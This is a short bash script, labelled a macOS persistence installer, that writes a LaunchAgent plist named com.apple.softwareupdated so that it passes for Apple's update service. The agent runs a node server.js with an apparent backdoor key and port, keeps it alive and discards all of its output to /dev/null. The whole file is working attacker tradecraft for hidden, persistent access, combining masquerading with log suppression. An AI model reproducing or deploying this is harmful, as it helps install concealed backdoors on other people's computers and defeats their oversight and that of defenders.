#!/bin/bash
# Persistence installer for macOS (launchd)
# Usage: sudo bash install_macos.sh [port] [key]

PORT="${1:-3000}"
KEY="${2:-BK_DEFAULT_KEY_v2_2024}"
APP_DIR="$(cd "$(dirname "$0")" && pwd)"
NODE="$(which node)"
USER="$(whoami)"
PLIST="$HOME/Library/LaunchAgents/com.apple.softwareupdated.plist"
LABEL="com.apple.softwareupdated"

cat > "$PLIST" << EOF
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
    <key>Label</key>
    <string>${LABEL}</string>
    <key>ProgramArguments</key>
    <array>
        <string>${NODE}</string>
        <string>${APP_DIR}/server.js</string>
    </array>
    <key>EnvironmentVariables</key>
    <dict>
        <key>NODE_BK_KEY</key>
        <string>${KEY}</string>
        <key>NODE_BK_PORT</key>
        <string>${PORT}</string>
    </dict>
    <key>RunAtLoad</key>
    <true/>
    <key>KeepAlive</key>
    <true/>
    <key>StandardOutPath</key>
    <string>/dev/null</string>
    <key>StandardErrorPath</key>
    <string>/dev/null</string>
</dict>
</plist>
EOF

launchctl unload "$PLIST" 2>/dev/null
launchctl load "$PLIST"

echo "[+] Installed. Label: $LABEL"
echo "    Port: $PORT  Key: $KEY"
echo "    launchctl list | grep softwareupdated"
